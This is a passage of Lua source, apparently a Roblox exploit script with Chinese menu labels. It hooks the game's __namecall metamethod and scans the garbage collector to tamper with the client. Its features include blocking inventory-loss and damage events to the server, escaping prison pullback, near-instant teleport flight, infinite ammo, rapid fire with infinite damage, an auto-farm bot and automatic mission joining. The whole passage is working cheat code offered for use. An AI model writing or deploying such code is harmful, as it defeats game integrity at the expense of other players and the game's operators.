        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end

            local currentPos = hrp.Position
            local remaining = targetPos - currentPos
            local distance = remaining.Magnitude

            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end

            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)

            local steps = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps

            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    local oldInvoke
    oldInvoke = hookmetamethod(game, "__namecall", newcclosure(function(self, ...)
        local method = getnamecallmethod()
        if enabled and self == PlayerFunc and method == "InvokeServer" then
            local args = {...}
            if args[1] == "getNavigationPoint" then
                local result = oldInvoke(self, ...)

                if typeof(result) == "Vector3" then
                    task.spawn(function()
                        startFlyTo(result + Vector3.new(0, 3, 0))
                    end)
                end

                return result
            end
        end
        return oldInvoke(self, ...)
    end))

    MT:Toggle({
        Title = "导航点传送",
        Default = false,
        Callback = function(state)
            enabled = state
        end
    })
end)

local ReplicatedStorage = game:GetService("ReplicatedStorage")
local remote = ReplicatedStorage:WaitForChild("Remote"):WaitForChild("PlayerEvent")

local enabled = false

local mt = getrawmetatable(game)
local oldNamecall = mt.__namecall

setreadonly(mt, false)

mt.__namecall = newcclosure(function(self, ...)
    local method = getnamecallmethod()
    if enabled and self == remote and method == "FireServer" then
        local args = {...}
        if args[1] == "modifyInventory" then
            return
        end
    end
    return oldNamecall(self, ...)
end)

setreadonly(mt, true)

MT:Toggle({
    Title = "防物品减少",
    Default = false,
    Callback = function(state)
        enabled = state
    end
})

run = function(func) func() end
run(function()
    local noDamageEnabled = false
    local mt              = getrawmetatable(game)
    local oldNamecall     = mt.__namecall
    setreadonly(mt, false)
    mt.__namecall = newcclosure(function(self, ...)
        local method = getnamecallmethod()
        local args   = {...}
        if noDamageEnabled and method == "FireServer" and tostring(self) == "PlayerEvent" then
            if args[1] == "takeDamage" then
                return
            end
        end

        return oldNamecall(self, ...)
    end)

    setreadonly(mt, true)
    MT:Toggle({
        Title = "防摔伤",
        Default = false,
        Callback = function(state)
            noDamageEnabled = state
        end
    })
end)
run = function(func) func() end
run(function()
    local pivotEnabled   = false
    local oldCharPivotTo = nil
    local oldNotify      = nil

    local function togglePivot(state)
        if state then
            if not oldCharPivotTo then
                local Algorithms = require(game.ReplicatedStorage.Modules.Algorithms)
                oldCharPivotTo = Algorithms.charPivotTo
                Algorithms.charPivotTo = function(...)
                    return nil
                end
            end
        else
            if oldCharPivotTo then
                local Algorithms = require(game.ReplicatedStorage.Modules.Algorithms)
                Algorithms.charPivotTo = oldCharPivotTo
                oldCharPivotTo = nil
            end
        end
    end

    local function toggleNotifyHook(state)
        local Core = require(game.Players.LocalPlayer.PlayerScripts.Framework.Core)
        if state then
            if not oldNotify then
                oldNotify = Core.notify
                Core.notify = function(config)
                    if config and config.message and string.find(config.message, "You can't leave prison yet") then
                        return nil
                    end
                    return oldNotify(config)
                end
            end
        else
            if oldNotify then
                Core.notify = oldNotify
                oldNotify = nil
            end
        end
    end

    MT:Toggle({
        Title = "防越狱拉回",
        Default = false,
        Callback = function(state)
            pivotEnabled = state
            togglePivot(state)
            toggleNotifyHook(state)
        end
    })
end)
local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local TextChatService = game:GetService("TextChatService")
    local StarterGui = game:GetService("StarterGui")

    local teamChineseNames = {
        Chef = "厨师",
        Civilian = "平民",
        Delivery = "配送员",
        Farmer = "农民",
        Fire = "消防员",
        Police = "警察",
        Medical = "医护人员",
        Prisoner = "囚犯",
        ["Road Service"] = "道路服务",
        Transit = "交通"
    }

    local teamColors = {
        Chef = Color3.fromRGB(255, 200, 0),
        Civilian = Color3.fromRGB(100, 200, 255),
        Delivery = Color3.fromRGB(255, 150, 50),
        Farmer = Color3.fromRGB(50, 200, 50),
        Fire = Color3.fromRGB(255, 50, 50),
        Police = Color3.fromRGB(50, 100, 255),
        Medical = Color3.fromRGB(255, 50, 255),
        Prisoner = Color3.fromRGB(255, 150, 150),
        ["Road Service"] = Color3.fromRGB(255, 255, 100),
        Transit = Color3.fromRGB(100, 255, 255)
    }

    local FUGITIVE_COLOR = Color3.fromRGB(255, 90, 60)

    local function isFugitive(player)
        if not player then return false end
        local wantedLevel = player:GetAttribute("WantedLevel")
        if wantedLevel and wantedLevel > 0 then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function enableTeamChat()
        pcall(function()
            StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.Chat, true)
        end)

        local chatWindow = TextChatService:FindFirstChildOfClass("ChatWindowConfiguration")
        local chatInput = TextChatService:FindFirstChildOfClass("ChatInputBarConfiguration")

        if chatWindow then chatWindow.Enabled = true end
        if chatInput then chatInput.Enabled = true end

        TextChatService.OnIncomingMessage = function(message)
            local properties = Instance.new("TextChatMessageProperties")
            if message.TextSource then
                local sender = Players:GetPlayerByUserId(message.TextSource.UserId)
                if sender then
                    local prefix

                    if isFugitive(sender) then
                        local c = FUGITIVE_COLOR
                        prefix = string.format(
                            "<font color=\"rgb(%d, %d, %d)\"><b>[逃犯]</b></font> ",
                            math.floor(c.R * 255), math.floor(c.G * 255), math.floor(c.B * 255)
                        )
                    elseif sender.Team then
                        local teamName = sender.Team.Name
                        local c = teamColors[teamName] or sender.TeamColor.Color
                        local cn = teamChineseNames[teamName] or teamName
                        prefix = string.format(
                            "<font color=\"rgb(%d, %d, %d)\"><b>[%s]</b></font> ",
                            math.floor(c.R * 255), math.floor(c.G * 255), math.floor(c.B * 255),
                            cn
                        )
                    else
                        prefix = "<font color=\"rgb(180, 180, 180)\">[无队伍]</font> "
                    end
                    properties.PrefixText = prefix .. (message.PrefixText or "")
                end
            end
            return properties
        end
    end

    local function disableTeamChat()

        TextChatService.OnIncomingMessage = function() end
    end

    MT:Toggle({
        Title = "显示聊天框",
        Default = false,
        Callback = function(Value)
            if Value then
                enableTeamChat()
            else
                disableTeamChat()
            end
        end
    })
end)
local Players     = game:GetService("Players")
local RS          = game:GetService("ReplicatedStorage")
local RunService  = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer

local Config = { VaultNotifier = false }

local NotificationLibrary = {}

local NotificationManager = {
    ActiveNotifications = {},
    Spacing = 10,
    StartYPosition = 20,
    CleanupTimer = nil
}

function NotificationManager:StartCleanupTimer()
    if self.CleanupTimer then return end
    self.CleanupTimer = RunService.Heartbeat:Connect(function()
        for i = #self.ActiveNotifications, 1, -1 do
            local notif = self.ActiveNotifications[i]
            if not notif or not notif.Gui or not notif.Gui.Parent then
                table.remove(self.ActiveNotifications, i)
            end
        end
    end)
end

function NotificationManager:CreateNotification(params)
    params = params or {}
    local title       = params.Title or "通知"
    local text        = params.Text or ""
    local duration    = params.Duration or 5
    local icon        = params.Icon or nil
    local strokeColor = params.StrokeColor or Color3.fromRGB(0, 200, 255)

    self:StartCleanupTimer()
    duration = math.max(1, tonumber(duration) or 5)

    local notification = Instance.new("ScreenGui")
    notification.Name = "Notification_" .. tick()
    notification.Parent = game:GetService("CoreGui")
    notification.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    notification.ResetOnSpawn = false

    local notificationHeight = 80
    local newYPosition = self.StartYPosition + (notificationHeight + self.Spacing) * #self.ActiveNotifications

    local frame = Instance.new("Frame")
    frame.Name = "NotificationFrame"
    frame.Size = UDim2.new(0, 250, 0, notificationHeight)
    frame.Position = UDim2.new(1, 300, 0, newYPosition)
    frame.AnchorPoint = Vector2.new(0, 0)
    frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    frame.BackgroundTransparency = 0.2
    frame.BorderSizePixel = 0
    frame.Parent = notification
    frame.ZIndex = 10

    local stroke = Instance.new("UIStroke")
    stroke.Name = "Stroke"
    stroke.Thickness = 2
    stroke.Color = strokeColor
    stroke.Transparency = 0.2
    stroke.Parent = frame

    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 10)
    corner.Parent = frame

    local titleContainer = Instance.new("Frame")
    titleContainer.Name = "TitleContainer"
    titleContainer.Size = UDim2.new(0.85, 0, 0, 25)
    titleContainer.Position = UDim2.new(0.05, 0, 0.1, 0)
    titleContainer.BackgroundTransparency = 1
    titleContainer.Parent = frame
    titleContainer.ZIndex = 11

    if icon then
        local iconImage = Instance.new("ImageLabel")
        iconImage.Name = "Icon"
        iconImage.Size = UDim2.new(0, 20, 0, 20)
        iconImage.Position = UDim2.new(0, 0, 0.5, 0)
        iconImage.AnchorPoint = Vector2.new(0, 0.5)
        iconImage.BackgroundTransparency = 1
        iconImage.Image = icon
        iconImage.Parent = titleContainer
        iconImage.ZIndex = 12
    end

    local titleLabel = Instance.new("TextLabel")
    titleLabel.Name = "TitleLabel"
    titleLabel.Size = UDim2.new(1, icon and -25 or 0, 1, 0)
    titleLabel.Position = UDim2.new(0, icon and 25 or 0, 0, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Text = "<font color='#00FFFF'>" .. title .. "</font>"
    titleLabel.RichText = true
    titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
    titleLabel.TextSize = 16
    titleLabel.Font = Enum.Font.GothamBold
    titleLabel.TextXAlignment = Enum.TextXAlignment.Left
    titleLabel.Parent = titleContainer
    titleLabel.ZIndex = 12

    local messageLabel = Instance.new("TextLabel")
    messageLabel.Name = "MessageLabel"
    messageLabel.Size = UDim2.new(0.85, 0, 0, 35)
    messageLabel.Position = UDim2.new(0.05, 0, 0.45, 0)
    messageLabel.BackgroundTransparency = 1
    messageLabel.Text = text
    messageLabel.RichText = true
    messageLabel.TextColor3 = Color3.fromRGB(220, 220, 220)
    messageLabel.TextSize = 14
    messageLabel.Font = Enum.Font.Gotham
    messageLabel.TextXAlignment = Enum.TextXAlignment.Left
    messageLabel.TextYAlignment = Enum.TextYAlignment.Top
    messageLabel.TextWrapped = true
    messageLabel.Parent = frame
    messageLabel.ZIndex = 11

    local closeButton = Instance.new("TextButton")
    closeButton.Name = "CloseButton"
    closeButton.Size = UDim2.new(0, 18, 0, 18)
    closeButton.Position = UDim2.new(0.9, 0, 0.1, 0)
    closeButton.BackgroundTransparency = 1
    closeButton.Text = "×"
    closeButton.TextColor3 = Color3.fromRGB(255, 255, 255)
    closeButton.TextSize = 18
    closeButton.Font = Enum.Font.GothamBold
    closeButton.Parent = frame
    closeButton.ZIndex = 11

    closeButton.MouseButton1Click:Connect(function()
        self:RemoveNotification(notification, true)
    end)

    frame.BackgroundTransparency = 1
    for _, child in pairs(frame:GetDescendants()) do
        if child:IsA("TextLabel") or child:IsA("ImageLabel") or child:IsA("TextButton") then
            child.Visible = false
        end
    end

    local notificationData = {
        Gui = notification,
        Frame = frame,
        Height = notificationHeight,
        Index = #self.ActiveNotifications + 1,
        CloseButton = closeButton,
        Duration = duration,
        CreatedAt = tick()
    }
    table.insert(self.ActiveNotifications, notificationData)

    frame:TweenPosition(UDim2.new(1, -270, 0, newYPosition),
        Enum.EasingDirection.Out, Enum.EasingStyle.Quad, 0.4, true)

    task.delay(0.2, function()
        if not frame or not frame.Parent then return end
        frame.BackgroundTransparency = 0.2
        for _, child in pairs(frame:GetDescendants()) do
            if child:IsA("TextLabel") or child:IsA("ImageLabel") or child:IsA("TextButton") then
                child.Visible = true
            end
        end
    end)

    notificationData.TimerActive = true
    coroutine.resume(coroutine.create(function()
        task.wait(duration)
        if notificationData.TimerActive and notification and notification.Parent then
            self:RemoveNotification(notification, false)
        end
    end))

    return notification
end

function NotificationManager:RemoveNotification(notificationToRemove, userClosed)
    local foundIndex = nil
    for i, data in ipairs(self.ActiveNotifications) do
        if data.Gui == notificationToRemove then
            foundIndex = i
            break
        end
    end

    if not foundIndex then
        if notificationToRemove and notificationToRemove.Parent then
            pcall(function() notificationToRemove:Destroy() end)
        end
        return
    end

    local data = self.ActiveNotifications[foundIndex]
    local frame = data.Frame
    data.TimerActive = false

    if frame and frame.Parent then
        frame:TweenPosition(UDim2.new(1, 300, 0, frame.Position.Y.Offset),
            Enum.EasingDirection.In, Enum.EasingStyle.Quad, 0.3, true)
        task.wait(0.3)
    end

    table.remove(self.ActiveNotifications, foundIndex)

    if notificationToRemove and notificationToRemove.Parent then
        pcall(function() notificationToRemove:Destroy() end)
    end

    self:RearrangeNotifications()
end

function NotificationManager:RearrangeNotifications()
    for i, data in ipairs(self.ActiveNotifications) do
        local newY = self.StartYPosition + (data.Height + self.Spacing) * (i - 1)
        if math.abs(data.Frame.Position.Y.Offset - newY) > 1 then
            data.Frame:TweenPosition(
                UDim2.new(1, -270, 0, newY),
                Enum.EasingDirection.Out, Enum.EasingStyle.Quad, 0.3, true
            )
        end
    end
end

function NotificationLibrary:ClearAll()
    for i = #NotificationManager.ActiveNotifications, 1, -1 do
        local n = NotificationManager.ActiveNotifications[i]
        if n and n.Gui then
            pcall(function() n.Gui:Destroy() end)
        end
    end
    NotificationManager.ActiveNotifications = {}
end

function NotificationLibrary:Notification(params)
    if type(params) ~= "table" then
        params = { Title = "错误", Text = "无效的参数", Duration = 3 }
    end
    params.Title    = params.Title or "通知"
    params.Text     = params.Text or ""
    params.Duration = tonumber(params.Duration) or 5
    params.Icon     = params.Icon or nil

    local ok, result = pcall(function()
        return NotificationManager:CreateNotification(params)
    end)
    if not ok then warn("通知创建失败:", result) end
    return result
end

local function getMyRoot()
    local ch = LocalPlayer.Character
    if not ch then return nil end
    return ch:FindFirstChild("HumanoidRootPart")
        or ch:FindFirstChild("UpperTorso")
        or ch:FindFirstChild("Torso")
        or ch:FindFirstChild("Head")
end

local function getInstancePos(instance)
    if not instance then return nil end
    if instance:IsA("BasePart") then
        return instance.Position
    elseif instance:IsA("Model") then
        local pp = instance.PrimaryPart
            or instance:FindFirstChild("HumanoidRootPart")
            or instance:FindFirstChildWhichIsA("BasePart")
        if pp then return pp.Position end
    end
    return nil
end

local function getDistanceTo(instance)
    local myRoot = getMyRoot()
    if not myRoot then return nil end
    local targetPos = getInstancePos(instance)
    if not targetPos then return nil end
    return math.floor((myRoot.Position - targetPos).Magnitude)
end

local state = {
    enabled    = false,
    connection = nil,
    vaults     = {},
}

local PlayerEvent = RS:WaitForChild("Remote"):WaitForChild("PlayerEvent")

local function getVaultInfo(ref)
    if typeof(ref) == "Instance" then
        return ref, ref.Name, ref
    elseif typeof(ref) == "string" then
        local last = ref:match("([^%.]+)$") or ref
        local inst = nil
        pcall(function()
            local node = game
            for part in ref:gmatch("[^%.]+") do
                local nxt = node:FindFirstChild(part)
                if not nxt then
                    local ok2, v = pcall(function() return node[part] end)
                    if ok2 then nxt = v end
                end
                if not nxt then error("stop") end
                node = nxt
            end
            inst = node
        end)
        return ref, last, inst
    elseif typeof(ref) == "number" then
        return "num_" .. ref, "Vault#" .. ref, nil
    end
    return tostring(ref), "未知金库", nil
end

local function getStage(secs)
    if secs <= 0 then return "open" end
    if secs <= 60 then return "soon" end
    return "far"
end

local function notifyVault(v, stage, secs)
    local now = tick()
    if now - (v.lastNotify or 0) < 1.5 then return end
    v.lastNotify = now

    local dist = getDistanceTo(v.instance)
    local distText = dist and string.format(" · %dm", dist) or ""

    if stage == "open" then
        NotificationLibrary:Notification({
            Title       = v.name .. " 已开启!",
            Text        = "现在可以抢了" .. distText,
            Duration    = 4,
            StrokeColor = Color3.fromRGB(60, 200, 90),
        })
    elseif stage == "soon" then
        NotificationLibrary:Notification({
            Title       = v.name,
            Text        = string.format("%d 秒后可抢%s", secs, distText),
            Duration    = 2.5,
            StrokeColor = Color3.fromRGB(240, 160, 40),
        })
    else
        NotificationLibrary:Notification({
            Title       = v.name,
            Text        = string.format("%d 秒后刷新%s", secs, distText),
            Duration    = 2.5,
            StrokeColor = Color3.fromRGB(210, 70, 70),
        })
    end
end

local function handleVaultEvent(vaultRef, p92)
    local key, name, instance = getVaultInfo(vaultRef)
    local v = state.vaults[key]
    if not v then
        v = { name = name, stage = nil, lastNotify = 0, instance = instance }
        state.vaults[key] = v
    end
    v.name = name
    if instance then v.instance = instance end

    if typeof(p92) ~= "number" then
        local s = tostring(p92)
        if v.stage ~= s then
            v.stage = s
            local dist = getDistanceTo(v.instance)
            local distText = dist and string.format(" · %dm", dist) or ""
            NotificationLibrary:Notification({
                Title       = name,
                Text        = s .. distText,
                Duration    = 2.5,
                StrokeColor = Color3.fromRGB(0, 200, 255),
            })
        end
        return
    end

    local secs     = math.floor(p92)
    local newStage = getStage(secs)
    if v.stage ~= newStage then
        v.stage = newStage
        notifyVault(v, newStage, secs)
    end
end

local function enableNotifier()
    if state.enabled then return end
    state.enabled = true

    state.connection = PlayerEvent.OnClientEvent:Connect(function(eventName, ...)
        if not state.enabled then return end
        if eventName ~= "robberyVaultTimer" then return end
        local vaultRef, p92 = ...
        local ok, err = pcall(handleVaultEvent, vaultRef, p92)
        if not ok then warn("[VaultNotifier]", err) end
    end)

    NotificationLibrary:Notification({
        Title       = "金库通知",
        Text        = "已开启",
        Duration    = 1.5,
        StrokeColor = Color3.fromRGB(60, 130, 200),
    })
end

local function disableNotifier()
    if not state.enabled then return end
    state.enabled = false

    if state.connection then
        state.connection:Disconnect()
        state.connection = nil
    end
    state.vaults = {}
    NotificationLibrary:ClearAll()

    NotificationLibrary:Notification({
        Title       = "金库通知",
        Text        = "已关闭",
        Duration    = 1.5,
        StrokeColor = Color3.fromRGB(150, 150, 150),
    })
end

_G.VaultNotifier = {
    enable    = enableNotifier,
    disable   = disableNotifier,
    isEnabled = function() return state.enabled end,
}

MT:Toggle({
    Title   = "金库刷新通知",
    Default = false,
    Callback = function(on)
        Config.VaultNotifier = on
        if on then
            enableNotifier()
        else
            disableNotifier()
        end
    end,
})
MT:Toggle({
    Title = "防甩飞",
    Value = false,
    Callback = function(value)
        _G.AntiFling = value
        while _G.AntiFling do
            pcall(function()
                if Player.Character and Player.Character:FindFirstChild("HumanoidRootPart") then
                    Player.Character.HumanoidRootPart.Anchored = true
                    Player.Character.HumanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
                    Player.Character.HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
                    Player.Character.HumanoidRootPart.Anchored = false
                end
            end)
            task.wait(0.1)
        end
    end
})
    MT:Toggle({ Title = "自动捡钱", Value = C.aM, Callback = function(s) C.aM = s end })
    run = function(func) func() end
    run(function()
        local player              = game:GetService("Players").LocalPlayer
        local backpack            = player.PlayerGui.Backpack
        local infiniteAmmoEnabled = false
        local activeConnections   = {}

        local function clearWeaponConnections(weapon)
            if activeConnections[weapon] then
                for _, conn in pairs(activeConnections[weapon]) do conn:Disconnect() end
                activeConnections[weapon] = nil
            end
        end
        local function setInfiniteAmmo(weapon)
            if not infiniteAmmoEnabled then clearWeaponConnections(weapon) return end
            clearWeaponConnections(weapon)
            activeConnections[weapon] = {}
            local config = weapon:FindFirstChild("Config")
            if config then
                local ammo = config:FindFirstChild("Ammo")
                if ammo then
                    local conn = ammo:GetPropertyChangedSignal("Value"):Connect(function()
                        if infiniteAmmoEnabled then ammo.Value = math.huge end
                    end)
                    table.insert(activeConnections[weapon], conn)
                    ammo.Value = math.huge
                end
                local totalAmmo = config:FindFirstChild("TotalAmmo")
                if totalAmmo then
                    local conn = totalAmmo:GetPropertyChangedSignal("Value"):Connect(function()
                        if infiniteAmmoEnabled then totalAmmo.Value = math.huge end
                    end)
                    table.insert(activeConnections[weapon], conn)
                    totalAmmo.Value = math.huge
                end
            end
        end
        for _, weapon in pairs(backpack:GetChildren()) do setInfiniteAmmo(weapon) end
        backpack.ChildAdded:Connect(function(weapon) task.wait(0.1); setInfiniteAmmo(weapon) end)
        MT:Toggle({
            Title = "无限子弹",
            Default = false,
            Callback = function(Value)
                infiniteAmmoEnabled = Value
                for _, weapon in pairs(backpack:GetChildren()) do setInfiniteAmmo(weapon) end
            end
        })
    end)
local FastFireEnabled = false
local modified = {}          
local origValues = {}        

local function scanAndPatch()
    local ok, garbage = pcall(getgc, true)
    if not ok or type(garbage) ~= "table" then return end

    for _, tbl in pairs(garbage) do
        if type(tbl) == "table" then

            local hasShoot = pcall(rawget, tbl, "SHOOT_MODE")
            local hasRPM = pcall(rawget, tbl, "RPM")
            local hasDamage = pcall(rawget, tbl, "DAMAGE")

            if hasShoot or hasRPM or hasDamage then
                if not modified[tbl] then
                    local rec = {}
                    local function patch(key, val)
                        local okGet, old = pcall(rawget, tbl, key)
                        if okGet and old ~= nil then
                            rec[key] = old
                            pcall(rawset, tbl, key, val)
                        end
                    end
                    patch("SHOOT_MODE", 2)
                    patch("RPM", math.huge)
                    patch("DAMAGE", math.huge)

                    if next(rec) then
                        modified[tbl] = true
                        origValues[tbl] = rec
                    end
                end
            end
        end
    end
end

local function restoreAll()
    for tbl, rec in pairs(origValues) do
        for k, v in pairs(rec) do
            pcall(rawset, tbl, k, v)
        end
    end
    modified   = {}
    origValues = {}
end

MT:Toggle({
    Title   = "快速射击",
    Default = false,
    Callback = function(value)
        FastFireEnabled = value
        if value then

            scanAndPatch()
        else
            restoreAll()
        end
    end
})
MT:Divider({ Title = "" })
MT:Divider({ Title = "" })
MT:Divider({ Title = "" })
MT:Divider({ Title = "" })
MT:Divider({ Title = "" })
MT:Divider({ Title = "" })
    local FT = DS:Tab({ Title = "刷钱", Icon = "money-bill-wave" })
local run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end
        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end

            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude

            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end

            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)

            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps

            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

task.spawn(function()
    function getDropOffPos()
        local gp       = rs:FindFirstChild("Gameplay")
        local missions = gp and gp:FindFirstChild("Missions")
        local active   = missions and missions:FindFirstChild("Active")
        if active then
            for _, m in ipairs(active:GetChildren()) do
                if m.Name and m.Name:find("^Farmer") then
                    for _, part in ipairs({m:FindFirstChild("DropOff"), m:FindFirstChild("Target"), m:FindFirstChild("Goal")}) do
                        if part and part:IsA("BasePart") then return part.Position end
                        if part and part:IsA("ObjectValue") and part.Value and part.Value:IsA("BasePart") then return part.Value.Position end
                    end
                end
            end
        end
        local entities = ws:FindFirstChild("Gameplay") and ws.Gameplay:FindFirstChild("Entities")
        if entities then
            local d = entities:FindFirstChild("DropOff")
            if d and d:IsA("BasePart") then return d.Position end
            if d and d:IsA("Model") then
                local pp = d.PrimaryPart or d:FindFirstChildWhichIsA("BasePart")
                if pp then return pp.Position end
            end
        end
    end

    function farmTp(pos)
        local c = lp.Character if not c then return end
        pcall(function() if pf then pf:InvokeServer("dropItem") end end)
        task.wait(0.1)
        _G.FlyTo(pos + Vector3.new(0, 3, 0))
        task.wait(0.6)
    end

    function inDropOff()
        local pos = getDropOffPos()
        if not pos then return false end
        local c = lp.Character if not c then return false end
        local r = c:FindFirstChild("HumanoidRootPart") if not r then return false end
        return (r.Position - pos).Magnitude < 10
    end

    function nearestPickUpPrompt()
        local c  = lp.Character if not c then return end
        local r  = c:FindFirstChild("HumanoidRootPart") if not r then return end
        local mp = r.Position
        local best, bestD
        for _, v in ipairs(ws:GetDescendants()) do
            if v:IsA("ProximityPrompt") and v.ActionText == "Pick Up" then
                local pp = v.Parent
                local pos
                if pp:IsA("BasePart") then pos = pp.Position
                elseif pp:IsA("Model") then
                    local cp = pp.PrimaryPart or pp:FindFirstChildWhichIsA("BasePart")
                    if cp then pos = cp.Position end
                end
                if pos then
                    local d = (pos - mp).Magnitude
                    if not bestD or d < bestD then
                        bestD = d
                        best = v
                    end
                end
            end
        end
        return best
    end

    function farmInteract(prompt)
        if not prompt then return end
        pcall(function()
            if fireproximityprompt then
                fireproximityprompt(prompt, 0)
                return
            end
        end)
        pcall(function()
            prompt:InputHoldBegin()
            task.wait(0.15)
            prompt:InputHoldEnd()
        end)
    end

    while task.wait(0.3) do
        if not C.farmBot then continue end
        if not inDropOff() then
            local dropPos = getDropOffPos()
            if dropPos then farmTp(dropPos) task.wait(0.5) end
        else
            local prompt = nearestPickUpPrompt()
            if prompt then farmInteract(prompt) end
        end
    end
end)

run(function()
    local Players           = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local LocalPlayer       = Players.LocalPlayer
    local PlayerFunc        = nil
    local remote = ReplicatedStorage:FindFirstChild(S_REMOTE)
    if remote then
        PlayerFunc = remote:FindFirstChild(S_PF)
    end
    if not PlayerFunc then return end

    local autoMissionEnabled = false
    local missionCoroutine   = nil
    local missionInterval    = 1
    local priorityHighReward = false

    local cachedTeamJobs     = nil
    local cachedTeamJobsTime = 0
    local TEAMJOBS_CACHE_TTL = 1

    local function getTeamJobs()
        local now = tick()
        if cachedTeamJobs and (now - cachedTeamJobsTime) < TEAMJOBS_CACHE_TTL then
            return cachedTeamJobs
        end

        local ok, result = pcall(function()
            for _, v in pairs(getgc(true)) do
                if type(v) == "table" then
                    local tj = rawget(v, "teamJobs")
                    if type(tj) == "table" then
                        return tj
                    end
                    for k, sub in pairs(v) do
                        if type(sub) == "table" and rawget(sub, "teamJobs") then
                            return rawget(sub, "teamJobs")
                        end
                    end
                end
            end
            return nil
        end)

        if ok and result then
            cachedTeamJobs = result
            cachedTeamJobsTime = now
            return result
        end
        return nil
    end

    local function hasActiveMission()
        local attr = LocalPlayer:GetAttribute("Mission")
        if attr and attr ~= "" and attr ~= false then
            return true
        end

        local teamJobs = getTeamJobs()
        if teamJobs then
            for _, job in pairs(teamJobs) do
                if type(job) == "table" then
                    if job.joined or job.active or job.inProgress or job.started
                       or job.state == "active" or job.state == "joined" then
                        return true
                    end
                end
            end
        end
        return false
    end

    local function getBestMission()
        local teamJobs = getTeamJobs()
        if not teamJobs then return nil end

        local bestId, bestScore = nil, -1
        for id, job in pairs(teamJobs) do
            if type(job) == "table" then
                local isJoined = job.joined or job.active or job.inProgress or job.started
                if not isJoined then
                    local profitability = job.profitability or 1
                    local reward        = job.reward or 0
                    local score         = profitability * 1000000 + reward
                    if not priorityHighReward then
                        return id
                    end
                    if score > bestScore then
                        bestScore = score
                        bestId = id
                    end
                end
            end
        end
        return bestId
    end

    local function joinMission(id)
        if not id then return false end
        local idStr = tostring(id)

        local ok1 = pcall(function()
            PlayerFunc:InvokeServer("talkToMission", idStr .. "join")
        end)
        if ok1 then return true end

        local ok2 = pcall(function()
            PlayerFunc:InvokeServer("talkToMission", idStr, "join")
        end)
        if ok2 then return true end

        local ok3 = pcall(function()
            PlayerFunc:InvokeServer("talkToMission", id, "join")
        end)
        return ok3
    end

    local function startMissionLoop()
        if missionCoroutine then
            task.cancel(missionCoroutine)
            missionCoroutine = nil
        end

        missionCoroutine = task.spawn(function()
            while autoMissionEnabled do
                pcall(function()
                    if not hasActiveMission() then
                        local bestMission = getBestMission()
                        if bestMission then
                            joinMission(bestMission)
                        end
                    end
                end)
                task.wait(missionInterval)
            end
        end)
    end

    FT:Toggle({
        Title = "自动接取任务",
        Default = false,
        Callback = function(Value)
            autoMissionEnabled = Value
            if Value then
                startMissionLoop()
            else
                if missionCoroutine then
                    task.cancel(missionCoroutine)
                    missionCoroutine = nil
                end
            end
        end
    })

    FT:Toggle({
        Title = "优先高收益任务",
        Default = false,
        Callback = function(Value)
            priorityHighReward = Value
        end
    })

    FT:Input({
        Title = "接取间隔",
        Value = "1",
        PlaceholderText = "输入间隔秒数",
        ClearTextOnFocus = false,
        Callback = function(text)
            local interval = tonumber(text)
            if interval and interval > 0 then
                missionInterval = interval
            end
        end
    })
end)

run(function()
    local safeModeEnabled = true
    local originPos = nil
    local delayMode = "距离测算"

    FT:Toggle({
        Title = "安全模式(出租车)",
        Value = true,
